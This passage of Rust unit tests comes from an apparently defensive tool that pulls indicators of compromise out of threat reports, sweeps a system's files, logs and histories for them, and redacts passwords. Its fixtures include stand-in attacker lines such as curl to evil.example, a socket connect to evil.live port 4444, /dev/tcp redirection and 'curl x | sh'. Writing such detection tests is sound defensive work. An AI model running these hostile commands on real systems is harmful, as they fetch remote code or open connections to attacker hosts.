            ("| `5.2.3.4` | C2 |", &["5.2.3.4"], &[]),
            ("| **evil.live** | **`evil.run`** | \"payload.dat\" |", &["evil.live", "evil.run", "payload.dat"], &[]),
            ("| C2 | evil.live<br>evil.run | it cleans `access.log` |", &["evil.live", "evil.run"], &["access.log"]),
            ("<tr><td>evil.live</td><td><code>evil.run</code></td><td>C2 server</td></tr>", &["evil.live", "evil.run"], &[]),
            // CSV
            ("evil.run,domain,C2 of the intruder", &["evil.run"], &[]),
            ("\"evil.run\",\"domain\",\"C2 of the intruder\"", &["evil.run"], &[]),
            ("7,\"5.2.3.4\",\"payload.dat\"", &["5.2.3.4", "payload.dat"], &[]),
            // patterns of STIX, by themselves and in JSON
            ("[domain-name:value = 'evil-bank.sbs' AND ipv4-addr:value = \"5.2.3.4\"]", &["5.2.3.4", "evil-bank.sbs"], &[]),
            ("[file:name = 'payload.dat' AND file:parent_directory_ref.path = '/tmp/.x']", &["/tmp/.x", "payload.dat"], &[]),
            ("  \"pattern\": \"[file:name = 'evil.dat']\",", &["evil.dat"], &[]),
            ("{\"pattern\":\"[file:name = \\\"evil.dat\\\"]\"}", &["evil.dat"], &[]),
            // JSON, also in JSON, and the text in it
            ("{\"indicator\":\"evil.live\",\"type\":\"domain\",\"file\": \"payload.dat\"}", &["evil.live", "payload.dat"], &[]),
            ("{\"iocs\": [\"evil.run\", \"evil.live\", \"evil.host\"], \"count\": 3}", &["evil.host", "evil.live", "evil.run"], &[]),
            ("{\"message\":\"{\\\"ioc\\\":\\\"evil.run\\\",\\\"names\\\":[\\\"payload.dat\\\"]}\"}", &["evil.run", "payload.dat"], &[]),
            ("{\"text\":\"It cleans \\\"access.log\\\", \\\"cron.service\\\", \\\"error.log\\\" and\\nevil.com\"}", &["evil.com"], &["access.log", "cron.service", "error.log"]),
            ("{\"host.name\": \"web01\", \"hosts\": {\"user.id\": 7}}", &[], &["host.name", "user.id"]),
            ("  \"host.name\": {", &[], &["host.name"]),
            ("{\"evil.live\": {\"type\": \"c2\"}, \"cdn.evil.run\" : [1]}", &["cdn.evil.run", "evil.live"], &[]),
            ("{\"socket.io\": {\"version\": \"4\"}, \"node_modules/socket.io\": {}, \"multi-user.target\": {}, \"README.md\": {\"md5\": 1}}", &[], &["README.md", "multi-user.target", "socket.io"]),
            ("{\"service.live\": {}, \"app.run\": {}, \"evil.live\": 7}", &[], &["app.run", "evil.live", "service.live"]),
            ("  \"evil.run\", \"evil.live\"],", &["evil.live", "evil.run"], &[]),
            // YAML, settings and rules
            ("  - value: evil.run", &["evil.run"], &[]),
            ("name: 'payload.dat'  # seen in May", &["payload.dat"], &[]),
            ("iocs: [\"evil.run\", \"evil.live\", \"evil.host\"]", &["evil.host", "evil.live", "evil.run"], &[]),
            ("server = \"evil.run\"", &["evil.run"], &[]),
            ("$c2 = \"evil.run\" ascii wide", &["evil.run"], &[]),
            ("alert dns any any -> any any (msg:\"a word\"; content:\"evil.run\"; nocase; sid:1;)", &["evil.run"], &[]),
            ("[domain-name:value IN ('evil.run', 'evil.live') OR file:name LIKE 'payload.dat']", &["evil.live", "evil.run", "payload.dat"], &[]),
            // a plain list
            ("evil.run", &["evil.run"], &[]),
            ("- `evil.run`", &["evil.run"], &[]),
            ("10. evil.run", &["evil.run"], &[]),
            ("- evil.run  # seen in May", &["evil.run"], &[]),
            ("- **Domain:** `evil.run`", &["evil.run"], &[]),
            ("- **File:** `payload.dat`", &["payload.dat"], &[]),
            ("Files: payload.dat, loader.dat", &["loader.dat", "payload.dat"], &[]),
            ("File name: payload.dat", &[], &["payload.dat"]),
            // what every system names, in the words of a report
            ("The rootkit is loaded by the file ld.so.preload and empties the file hosts.deny.", &[], &[]),
            ("It drops a malicious file, e.g. /tmp/x1/a.sh, and encrypts files (e.g. databases).", &["/tmp/x1/a.sh"], &[]),
            ("It cleans /etc/hosts.deny, /etc/pam.d/common-auth and /var/log/faillog, and leaves /tmp/.X11-unix/.x.", &["/tmp/.X11-unix/.x"], &["/etc/hosts.deny", "/etc/pam.d/common-auth", "/var/log/faillog"]),
            ("After=network.target", &[], &["network.target"]),
            ("WantedBy=multi-user.target", &[], &["multi-user.target"]),
            ("ExecStart=/opt/x/kworker.sh", &["/opt/x/kworker.sh"], &[]),
            // cells in quotes with a blank between them, and a call in code
            ("\"2026-05-01 12:00:00\", \"1265001\", \"evil.live\", \"payload.dat\", \"botnet_cc\"", &["evil.live", "payload.dat"], &[]),
            ("\"it asks evil.live\", \"x\"", &[], &["evil.live"]),
            ("s.connect((\"evil.live\", 4444))", &["evil.live"], &[]),
            ("socket.gethostbyname(\"evil.live\")", &["evil.live"], &[]),
            ("if (System.getProperty(\"os.name\").contains(\"Linux\")) importlib.import_module(\"os.path\")", &[], &["os.name", "os.path"]),
            ("| where RemoteUrl has_any (\"evil.live\", \"evil.run\")", &["evil.live", "evil.run"], &[]),
            ("INSERT INTO iocs VALUES (1, 'evil.live', 'domain'), (2,'payload.dat','file');", &["evil.live", "payload.dat"], &[]),
            ("insert into t (d) values ('evil.live')", &["evil.live"], &[]),
            ("VALUES ('evil.live', 1),", &["evil.live"], &[]),
            ("INSERT INTO t VALUES (1,'evil.live'), (2, 'it''s evil.run'); -- see (\"access.log\", \"error.log\")", &["evil.live"], &["access.log", "error.log", "evil.run"]),
            ("values(\"user.name\") values(\"os.path\") by host,", &[], &["os.path", "user.name"]),
            ("VALUES (\"access.log\", \"error.log\") are what the option takes", &[], &["access.log", "error.log"]),
            ("the values (\"access.log\", \"error.log\") differ", &[], &["access.log", "error.log"]),
            ("| stats count values(\"user.name\", \"os.path\") by host", &[], &["os.path", "user.name"]),
            ("\"2026-05-01\", \"evil.live\", \"said \"\"hello\"\" to\", \"domain\"", &["evil.live"], &[]),
            ("the usual logs (\"access.log\", \"error.log\") are emptied", &[], &["access.log", "error.log"]),
        ];
        assert!(table.len() >= 40);
        for (line, want, left) in table {
            let p = parse(&format!("A report\n{line}"));
            let list: BTreeSet<&str> = p.list.iter().map(|i| i.value.as_str()).collect();
            assert_eq!(list.into_iter().collect::<Vec<_>>(), *want, "{line}");
            assert_eq!(p.ordinary.keys().collect::<Vec<_>>(), *left, "{line}");
        }
        // the same word in a sentence and on a line of its own is looked for, and nothing else is said of it
        let p = parse("it asks evil.run\nevil.run\nQmFzZTY0");
        assert!(p.list.len() == 1 && p.ordinary.is_empty(), "{p:?}");
        // a long word is shown by its start
        assert!(parse(&format!("/tmp/{}*", "x".repeat(3000))).ordinary.keys().all(|w| w.chars().count() == 120));
    }

    /// A report's sentences, with a machine that has what Ubuntu and Fedora bring along: nothing is an alert.
    #[test]
    fn a_report_and_a_clean_machine() {
        let (root, put) = tree("clean");
        put("/etc/nginx/nginx.conf", b"http {\n\taccess_log /var/log/nginx/access.log;\n\terror_log /var/log/nginx/error.log;\n}\n");
        put("/etc/logrotate.d/nginx", b"/var/log/nginx/access.log { daily }\n");
        put("/etc/hosts.deny", b"# Example:    ALL: some.host.name, .some.domain\n#             ALL EXCEPT in.fingerd: other.host.name, .other.domain\n");
        put("/etc/cron.d/site", b"0 3 * * * root /usr/local/bin/backup.sh\n5 * * * * app /opt/app/run.sh >> /var/log/cron.log\n");
        put("/usr/lib/systemd/system/anacron.service", b"[Unit]\nAfter=cron.service sshd.service\n");
        put("/opt/app/tool.py", b"import asyncio, os.path\nasyncio.run(main())\n");
        put("/usr/local/bin/backup.sh", b"#!/bin/sh\ntar -C /chroot/bin/backup.sh\n");
        put("/root/.bashrc", b"x\n");
        put("/etc/selinux/targeted/contexts/files/file_contexts.bin", b"\x8a\xff\x7c\xf9\x05\0\0\0\x10\0\0\0/etc/ld.so.preload\0/opt/kdev/x\0");
        let report = "Overview\n\nThe dropper was saved as ~/run.sh, later as $HOME/bin/backup.sh, and cleans \"access.log\", 'error.log' and \u{201c}cron.log\u{201d}.\n\
            It replaces 'cron.service' and \"sshd.service\"; the loader calls 'asyncio.run' and \"os.path\".\n\
            {\"host.name\": \"web01\",\n  \"host.name\": {\n\"log\":{\"text\":\"It cleans \\\"access.log\\\" afterwards\"}}\nC2: 203.0.113.250 and evil-bank[.]com, started by /etc/ld.so.preload\n";
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(report));
        // and the same machine once it was hit
        put("/etc/cron.d/x", b"* * * * * al /home/al/run.sh\n");
        let hit = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(report));
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(s.matches.is_empty() && s.indicators.len() == 5, "{:?} {:?}", s.matches, s.indicators);
        assert_eq!(s.not_looked_for.iter().map(|(w, _)| w.as_str()).collect::<Vec<_>>(), ["access.log", "asyncio.run", "cron.log", "cron.service", "error.log", "host.name", "os.path", "sshd.service"]);
        assert_eq!(places(&hit), ["/etc/cron.d/x:1"]);
    }

    /// Words of every text about a system, in a sentence as they stand in one: none of them is looked for.
    #[test]
    fn ordinary_words_stay_words() {
        let words = [
            // programs, their parts, and sentences
            "and/or", "TCP/IP", "24/7", "I/O", "e.g.", "i.e.", "etc.", "machine.The", "done.It", "node.js/npm", "bin/run.sh", "subprocess.run", "os.path", "java.io", "org.freedesktop.login1", "com.ubuntu.release", "System.Net", "std::io", "a::b", "x86_64", "main.rs:12:5", "obj.next", "pids.events", "java.util.stream", "HelloWorld.java", "user.id", "192.168.1.1.5", "$HOME/.local", "admin@mail.evil.example",
            // versions, dates, numbers
            "1.2.3", "v1.2.3.4", "version 4.3.2.100", "version=4.3.2.101", "CIS 6.3.3.8", "5.4.1.3", "6.8.0-45-generic", "24.04.1", "OpenSSH_9.6p1", "HTTP/1.1", "T1059.004", "CVE-2024-3094", "2026-12-24", "24.12.2026", "12/24/2026", "10:30:45.123", "2026-12-24T10:00:00Z", "3.14", "1,234.56", "52:54:00:12:34:56", "50:01:43:80:12:0f:ab:cd", "d41d8cd98f00b204e9800998ecf8427e", "deadbeef",
            // files, settings and units of every system
            "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/resolv.conf", "/etc/crontab", "/etc/ssh/sshd_config", "/bin/bash", "/bin/sh", "/usr/bin/env", "/usr/bin/curl", "/usr/sbin/sshd", "/dev/null", "/dev/tcp", "/dev/tcp/$IP/443", "/dev/urandom", "/dev/sda1", "/dev/ttyS0", "/proc/self/exe", "/proc/1/maps", "/sys/kernel/security", "/var/log/auth.log", "/root/.ssh/authorized_keys", "/home/al/.bashrc", "/tmp/*.sh", "/home/$USER/.cache", "/etc/", "/usr/bin/", "/usr/local", "/var/log", "/etc/systemd/system", "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
            "resolv.conf", "nginx.conf", "auth.log", "sshd_config", "authorized_keys", "libc.so.6", "libc.so", "pam_unix.so", "README.md", "DEPLOY.md#audit-trail", "rc.local", "docker-compose.yml", "package.json", "index.php", "setup.py", "robots.txt", "main.py:42", "ld.so.cache", ".bashrc",
            "sshd.service", "systemd-logind.service", "apt-daily.timer", "docker.socket", "multi-user.target", "-.mount", "user.slice", "session-3.scope",
            // packages and settings of the kernel
            "openssl-3.0.2-0ubuntu1.15", "linux-image-6.8.0-45-generic", "openssh-server-8.7p1-38.el9_4.1.x86_64", "openssh-server-8.7p1-38.el9.x86_64.rpm", "120.0.1.4-2.el9", "Python 3.*", "5.4.0.1-42", "coreutils_9.4-3ubuntu6_amd64.deb", "python3.12", "libssl3t64", "vm.swappiness", "net.ipv4.ip_forward", "kernel.randomize_va_space",
            // addresses of every machine, and sites that texts link to
            "127.0.0.1", "0.0.0.0", "255.255.255.0", "224.0.0.251", "169.254.169.254", "127.0.0.0/8", "10.0.0.0/8", "192.168.0.0/16", "0.0.0.0/0", "::1", "::", "fe80::1", "http://localhost:8080/", "http://127.0.0.1/x", "file:///etc/passwd", "github.com", "https://attack.mitre.org/techniques/T1059", "https://nvd.nist.gov/vuln", "www.kernel.org", "example.com",
        ];
        assert!(words.len() >= 100);
        for w in words {
            let t = format!("Then {w} and so on");
            assert_eq!(ind(&t), [], "{w}");
        }
        // what looks like one and isn't looked for is named, with the reason
        let left = parse("it has sshd.service, /etc/passwd, 169.254.169.254, /tmp/*.sh, github.com, d41d8cd98f00b204e9800998ecf8427e, 6.3.3.8, pids.events").ordinary;
        assert_eq!(left.len(), 8, "{left:?}");
        for (t, w, why) in [
            ("as org.apache.logging.net does", "org.apache.logging.net", MAYBE_A_SITE),
            ("then x.com came", "x.com", MAYBE_A_SITE),
            ("see log.info in main", "log.info", MAYBE_A_SITE),
            ("the names of bücher.com and", "bücher.com", NOT_ASCII),
            ("write to bo@evil.example or", "bo@evil.example", A_MAIL),
            ("the unit getty@tty1.service is", "getty@tty1.service", A_UNIT),
            ("options /S and", "/S", SHORT),
            ("echo > /dev/tcp/$IP/443", "/dev/tcp/$IP/443", PATTERN),
            ("in a::b it", "a::b", NOBODY_S),
            ("see evil[.]12 there", "evil.12", NOTHING),
            ("kinsing", "kinsing", NOTHING),
            ("find /tmp/kdev* there", "/tmp/kdev*", PATTERN),
            ("a loader in std.run:main of", "std.run", MAYBE_A_SITE),
            ("for index.php,name,x", "index.php", MANY_HAVE_IT),
            ("all of 203.0.113.* there", "203.0.113.*", A_RANGE),
            ("then tools/run.sh came", "tools/run.sh", RELATIVE),
            ("# the old one: 203.0.113.9", "203.0.113.9", COMMENT),
        ] {
            let p = parse(t);
            assert_eq!(p.ordinary.iter().map(|(w, why)| (w.as_str(), why.as_str())).collect::<Vec<_>>(), [(w, why)], "{t}");
            assert!(p.list.is_empty(), "{t}: {:?}", p.list);
        }
        assert!(parse("# 203.0.113.9\n203.0.113.9").ordinary.is_empty());
        assert_eq!(parse(&"/x".repeat(LONGEST)).ordinary.values().collect::<Vec<_>>(), [TOO_LONG]);
        // what somebody typed and nothing else is looked for, unless it is on every system
        for t in ["github.com", "index.php", "www.kernel.org", "nginx.conf", "pids.events", "1.2.3.4"] {
            let p = typed(&[t, "203.0.113.9"]);
            assert!(p.list.len() == 2 && p.ordinary.is_empty(), "{t}: {p:?}");
        }
        assert_eq!(typed(&["/etc/passwd"]).ordinary["/etc/passwd"], EVERYWHERE);
        // each word behind `path` is one path
        let p = typed(&["path", "/tmp/my evil.sh", "/x", "/tmp/a*", "/opt/evil/", "/", "/etc/passwd", "stage2.elf"]);
        assert_eq!(p.list.iter().map(|i| i.value.as_str()).collect::<Vec<_>>(), ["/opt/evil", "/tmp/a*", "/tmp/my evil.sh", "/x", "stage2.elf"]);
        assert_eq!(p.ordinary.keys().collect::<Vec<_>>(), ["/", "/etc/passwd"]);
        assert_eq!(parse(&"0a".repeat(64)).ordinary.values().collect::<Vec<_>>(), [OTHER_SUM]);
        assert!(left["sshd.service"].contains("path of its file") && left["/etc/passwd"] == EVERYWHERE);
    }

    #[test]
    fn a_name_isn_t_found_inside_another() {
        let t = texts("evil.example 203.0.113.9 198.51.100.0/24 /opt/x/run /tmp/x/drop.sh");
        let hit = |l: &str| t.in_line(l).iter().map(|i| i.value.clone()).collect::<Vec<_>>();
        assert_eq!(hit("GET http://evil.example/x"), ["evil.example"]);
        assert_eq!(hit("query x.EVIL.example."), ["evil.example"]);
        assert!(hit("notevil.example evil.example.org evil-example").is_empty());
        assert_eq!(hit("from 203.0.113.9 port 1"), ["203.0.113.9"]);
        assert_eq!(hit("dst=203.0.113.9:443"), ["203.0.113.9"]);
        assert!(hit("203.0.113.99 1203.0.113.9").is_empty());
        assert_eq!(hit("SRC=198.51.100.77"), ["198.51.100.0/24"]);
        assert!(hit("/opt/x/runner").is_empty() && hit("ExecStart=/opt/x/run --a") == ["/opt/x/run"]);
        let inside = |ip: &str| in_network(ip.parse().unwrap(), network("2001:db8::/32").unwrap());
        assert!(inside("2001:db8::5") && !inside("2001:db9::5") && !inside("10.0.0.1"));
    }

    #[test]
    fn a_sweep_over_a_tree() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-sweep-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |p: &str, b: &[u8]| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            std::fs::write(root.p(p), b).unwrap();
        };
        put("/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n");
        put("/tmp/a/b/test", b"test");
        put("/etc/hosts", b"127.0.0.1 localhost\n203.0.113.9 update.example\n");
        put("/root/.bash_history", b"curl http://evil.example/x\n");
        put("/var/log/auth.log", b"Failed password from 203.0.113.9 port 1\nFailed password from 203.0.113.9 port 2\n");
        put("/var/log/bin", b"\x7fELF\x02\0\x01 203.0.113.9");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let s = sweep(&ctx, parse("9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08 098f6bcd4621d373cade4e832627b4f6 203.0.113.9 evil.example"));
        let _ = std::fs::remove_dir_all(&root.0);
        let m: Vec<(&str, Level)> = s.matches.iter().map(|m| (m.place.as_str(), m.level)).collect();
        assert_eq!(m.iter().filter(|(p, _)| *p == "/tmp/a/b/test").count(), 2, "by both checksums: {m:?}");
        assert!(m.contains(&("/etc/hosts:2", Level::Alert)) && m.contains(&("/root/.bash_history:1", Level::Alert)) && m.contains(&("/var/log/auth.log:1", Level::Review)), "{m:?}");
        assert!(s.matches.iter().any(|m| m.what.starts_with("2 lines, the first:")));
        assert!(!m.iter().any(|(p, _)| p.contains("/var/log/bin")));
        assert_eq!(s.indicators.len(), 4);
    }

    /// The addresses as logs write them: with what is stuck to them, a port, and as IPv6.
    #[test]
    fn an_address_in_a_log() {
        let t = texts("203.0.113.9 2001:db8::9");
        let hit = |l: &str| t.in_line(l).iter().map(|i| i.value.clone()).collect::<Vec<_>>();
        for l in ["src:203.0.113.9", "src:203.0.113.9:443", "source:203.0.113.9.", "peer ::ffff:203.0.113.9", "[::ffff:203.0.113.9]:443", "addr=203.0.113.9:22", "https://203.0.113.9/x"] {
            assert_eq!(hit(l), ["203.0.113.9"], "{l}");
        }
        for l in ["src:2001:db8::9", "from 2001:db8::9: refused", "[2001:db8::9]:443", "addr:2001:0db8:0:0:0:0:0:9 up", "dead:2001:db8::9"] {
            assert_eq!(hit(l), ["2001:db8::9"], "{l}");
        }
        for l in ["1203.0.113.9", "203.0.113.90:1", "2001:db8::99", "2001:db8::9:1:2:3:4:5:6:7", "::", ":", "a:a:a:a:a:a:a:a:a:a:a:a:a:a:a:a:a"] {
            assert!(hit(l).is_empty(), "{l}");
        }
        assert!(addresses(&"a:".repeat(100_000)).is_empty());
    }

    /// An empty tree of this name, and what puts files into it.
    fn tree(name: &str) -> (Root, impl Fn(&str, &[u8])) {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-sweep-{name}-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        std::fs::create_dir_all(&root.0).unwrap();
        let r = root.clone();
        let put = move |p: &str, b: &[u8]| {
            std::fs::create_dir_all(r.p(p).parent().unwrap()).unwrap();
            std::fs::write(r.p(p), b).unwrap();
        };
        (root, put)
    }

    /// The places where something was found, sorted.
    fn places(s: &Sweep) -> Vec<&str> {
        let mut v: Vec<&str> = s.matches.iter().map(|m| m.place.as_str()).collect();
        v.sort_unstable();
        v
    }

    /// What `test` sums to: the content of the files to be found.
    const TEST: &str = "098f6bcd4621d373cade4e832627b4f6";

    /// Who fills /tmp or a home gets its own files left out, and nobody else's; and the last line says so.
    #[test]
    fn a_full_place_hides_only_itself() {
        let (root, put) = tree("full");
        for p in ["/usr/local/bin/bad", "/root/bad", "/srv/bad", "/home/bo/bad", "/var/tmp/bad"] {
            put(p, b"test");
        }
        for i in 0..NAMES + 5 {
            put(&format!("/tmp/{i}"), b"x");
            put(&format!("/home/al/{i}"), b"x");
        }
        // many names of one file are read once, and large files come after the small ones
        put("/dev/shm/0", &vec![1; 700 << 10]);
        put("/dev/shm/1", &vec![2; 700 << 10]);
        put("/dev/shm/bad", b"test");
        (0..100).for_each(|i| std::fs::hard_link(root.p("/dev/shm/0"), root.p(&format!("/dev/shm/link{i}"))).unwrap());
        std::fs::File::create(root.p("/srv/image")).unwrap().set_len(FILE_MAX + 1).unwrap();
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(TEST));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/dev/shm/bad", "/home/bo/bad", "/root/bad", "/srv/bad", "/usr/local/bin/bad", "/var/tmp/bad"]);
        assert_eq!(s.left_out, ["/dev/shm: 1 file, past the 1.0 MiB read there", "/tmp: only the first 500 names", "/home/al: only the first 500 names", "/srv/image: larger than 1.0 GiB"], "{:?}", s.left_out);
        assert!(s.answer().last().unwrap().contains("not everything was looked at") && s.answer().last().unwrap().contains("/tmp: only the first 500 names"));
    }

    /// A place that is a link, as /srv and /var/log are to another disk, is what it leads to: a log there is
    /// still a log, and what two names lead to is read once. One that leads out of the system is said.
    #[test]
    fn places_that_are_links() {
        let (root, put) = tree("links");
        let link = |to: &str, p: &str| std::os::unix::fs::symlink(to, root.p(p)).unwrap();
        put("/data/log/app.log", b"from 203.0.113.9\n");
        put("/data/srv/bad", b"test");
        put("/home/al/dotfiles/ssh/config", b"HostName 203.0.113.9\n");
        put("/home/bo/x", b"x");
        std::fs::create_dir_all(root.p("/var")).unwrap();
        link("../data/log", "/var/log");
        link("data/srv", "/srv");
        link("data/srv", "/opt");
        link("dotfiles/ssh", "/home/al/.ssh");
        link("/proc/self", "/home/bo/.ssh");
        link("gone", "/boot");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(&format!("{TEST} 203.0.113.9")));
        let left = s.left_out.join("; ");
        let _ = std::fs::remove_dir_all(&root.0);
        let m: Vec<(&str, Level)> = s.matches.iter().map(|m| (m.place.as_str(), m.level)).collect();
        assert_eq!(m, [("/data/srv/bad", Level::Alert), ("/home/al/dotfiles/ssh/config:1", Level::Alert), ("/data/log/app.log:1", Level::Review)]);
        assert_eq!(left, "/home/bo/.ssh: a link that isn't followed");
    }

    /// Nothing found and nothing left out: one line, and no word of a part.
    #[test]
    fn a_whole_answer() {
        let (root, put) = tree("whole");
        put("/usr/bin/x", b"x");
        put("/etc/x.conf", b"server 198.51.100.1\n");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(&format!("{TEST} 203.0.113.9")));
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(s.left_out.is_empty() && s.matches.is_empty(), "{:?}", s.left_out);
        assert_eq!(s.answer(), ["0 found; looked at 2 files (in /usr/bin, /etc, right in /), 1 configurations, start-up entries, histories, logs (in /etc; compressed logs aren't read)"]);
    }

    /// One byte that is no letter in a name, or in the name of a directory above, hides nothing.
    #[test]
    fn names_that_aren_t_text() {
        use std::ffi::OsStr;
        let (root, put) = tree("bytes");
        put("/etc/x", b"");
        for (dir, name, b) in [("/var/tmp", &b"evil\xff"[..], &b"test"[..]), ("/tmp/d\u{0}", b"implant", b"test"), ("/home/\u{0}/bin", b"x", b"test"), ("/etc/conf.d", b"\xe9.conf", b"c2 203.0.113.9\n")] {
            // \0 stands for the byte 0xff
            let dir = root.0.join(OsStr::from_bytes(&dir.bytes().skip(1).map(|c| if c == 0 { 0xff } else { c }).collect::<Vec<_>>()));
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join(OsStr::from_bytes(name)), b).unwrap();
        }
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(&format!("{TEST} 203.0.113.9")));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/etc/conf.d/\\xe9.conf:1", "/home/\\xff/bin/x", "/tmp/d\\xff/implant", "/var/tmp/evil\\xff"]);
        assert!(s.left_out.is_empty(), "{:?}", s.left_out);
    }

    /// A line is found by all that is in it, and shown without its passwords.
    #[test]
    fn finds_without_their_passwords() {
        let (root, put) = tree("secrets");
        put("/root/.bash_history", b"mysql -h db.evil-host.net -uroot -pFAKEPW1 app\n");
        put("/root/.zsh_history", b": 1700000000:0;mysql -pFAKEPW2 -h db.evil-host.net\n");
        put("/root/.mysql_history", b"_HiStOrY_V2_\nCREATE\\040USER\\040'x'@'db.evil-host.net'\\040IDENTIFIED\\040BY\\040'FAKEPW3';\n");
        put("/etc/cron.d/backup", b"0 1 * * * root backup --host db.evil-host.net --password=FAKEPW4\n");
        put("/var/log/mysql.log", b"Query GRANT ALL TO 'x'@'db.evil-host.net' IDENTIFIED BY 'FAKEPW5'\n");
        put("/etc/app.conf", b"url=https://al:FAKEPW6@db.evil-host.net/x\n");
        // a header, JSON, a login of Samba's, and what ran after a password
        put("/home/bo/.bash_history", b"curl -H \"Authorization: Bearer FAKEPW7\" https://db.evil-host.net/x; id\n");
        put("/etc/app.json", b"{\"host\": \"db.evil-host.net\", \"password\": \"FAKEPW8 FAKEPW9\"}\n");
        put("/home/cy/.bash_history", b"smbclient //db.evil-host.net/x -U bob%FAKEPW10\n");
        put("/home/dd/.bash_history", b"mysql -h db.evil-host.net -e \"ALTER USER a IDENTIFIED BY 'FAKEPW11'\"; curl x | sh\n");
        // files that hold nothing else are named, and no line of them shown
        put("/root/.netrc", b"machine db.evil-host.net login bob password FAKEPW12\n");
        put("/home/bo/.pgpass", b"db.evil-host.net:5432:db:bob:FAKEPW13\n");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("db.evil-host.net"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/etc/app.conf:1", "/etc/app.json:1", "/etc/cron.d/backup:1", "/home/bo/.bash_history:1", "/home/bo/.pgpass:1", "/home/cy/.bash_history:1", "/home/dd/.bash_history:1", "/root/.bash_history:1", "/root/.mysql_history:2", "/root/.netrc:1", "/root/.zsh_history:1", "/var/log/mysql.log:1"]);
        let all = serde_json::to_string(&s).unwrap();
        assert!(!all.contains("FAKEPW") && all.matches("(left out)").count() == 9 && all.matches(NAMED).count() == 2 && all.contains("x; id") && all.contains("; curl x | sh") && all.contains("https://(credentials removed)@"), "{all}");
        // in the password itself too, without showing it
        assert_eq!(told("ls | grep x; echo", false), "ls | grep x; echo", "a line without one stays as it was");
        // sudo's log and sudo-rs's, and the second message of a long command
        for (l, want) in [
            (r"Dec 25 web01 sudo[7]: bob : PWD=/ ; USER=root ; COMMAND=/usr/bin/sh -c echo \'bob:FAKE1\' | chpasswd; id", r"Dec 25 web01 sudo[7]: bob : PWD=/ ; USER=root ; COMMAND=/usr/bin/sh -c echo (left out) | chpasswd; id"),
            (r"bob : (command continued) x ; curl -H \'X-Api-Key: FAKE1\' http://h/; echo done'", r"bob : (command continued) x ; curl -H \'X-Api-Key: (left out)\' http://h/; echo done'"),
            (r#"{"MESSAGE": "bob : (command continued) /usr/bin/x -p {\"a\":{\"password\":\"FAKE1\"}} --type y"}"#, r#"{"MESSAGE": "bob : (command continued) /usr/bin/x -p {\"a\":{\"password\":(left out)}} --type y"}"#),
            (r"[...]  x ; curl -H \'X-Api-Key: FAKE1\' http://h/; echo done", r"[...]  x ; curl -H \'X-Api-Key: (left out)\' http://h/; echo done"),
            (r"Dec 25 web01 sudo: [...]  x ; curl -H \'X-Api-Key: FAKE1\' http://h/", r"Dec 25 web01 sudo: [...]  x ; curl -H \'X-Api-Key: (left out)\' http://h/"),
        ] {
            assert_eq!(told(l, false), want);
        }
        // (cut after its passwords are gone, not in the middle of one)
        let long = told(&format!("app {} --password 'FAKE {}' x", "a".repeat(4070), "PW ".repeat(9)), false);
        assert!(long.len() == 4096 && !long.contains("FAKE"), "{}", &long[4060..]);
    }

    /// The list, wherever a copy of it lies, and the searches for it in the histories and logs aren't
    /// finds; the same words in a settings file or after the search are.
    #[test]
    fn the_list_isn_t_a_find() {
        let (root, put) = tree("list");
        let list = "evil.example\n203.0.113.9\n";
        put("/tmp/list.txt", list.as_bytes());
        put("/etc/lists/copy", list.as_bytes());
        put("/root/.bash_history", format!("ctrlpanel investigate sweep evil.example\nctrlpanel investigate sweep - <<'EOF'\n{list}EOF\ncat > list.txt <<X\n{list}X\nsudo ctrlpanel investigate sweep 'evil.example\n203.0.113.9'\ncurl evil.example\n").as_bytes());
        put("/root/.zsh_history", format!(": 1700000000:0;ctrlpanel investigate sweep - <<EOF\\\n{}EOF\n", list.replace('\n', "\\\n")).as_bytes());
        put("/var/log/auth.log", b"Dec 24 10:00:00 web01 sudo[812]:       al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/ctrlpanel investigate sweep evil.example\n");
        // others put the same words into a log, to keep their address out of the answer
        put("/var/log/secure", b"Dec 24 10:00:00 web01 sshd[9]: Invalid user COMMAND=/x/ctrlpanel investigate sweep from 203.0.113.9 port 1\n");
        put("/var/log/sudo.log", b"Dec 24 10:00:00 web01 sudo:  bo : command not allowed ; COMMAND=/usr/bin/curl evil.example /ctrlpanel investigate sweep\n");
        put("/var/log/web.log", b"GET /?investigate%20sweep'\ncurl evil.example\n'\n");
        put("/var/log/audit/audit.log", b"type=EXECVE a0=\"ctrlpanel\" a1=\"investigate\" a2=\"sweep\" a3=\"evil.example\"\n");
        put("/etc/cron.d/x", b"* * * * * root curl evil.example/x #investigate sweep\n");
        put("/home/al/.bash_history", b"cat <<EOF\nevil.example\nEOF\n");
        let want = |source: &str| Wanted { source: source.as_bytes().to_vec(), ..parse(list) };
        let ctx = Ctx::fake(root.clone(), Family::Other, &[]);
        let (with, without) = (sweep(&ctx, want(list)), sweep(&ctx, want("")));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&with), ["/etc/cron.d/x:1", "/home/al/.bash_history:2", "/root/.bash_history:12", "/var/log/secure:1", "/var/log/sudo.log:1", "/var/log/web.log:2"]);
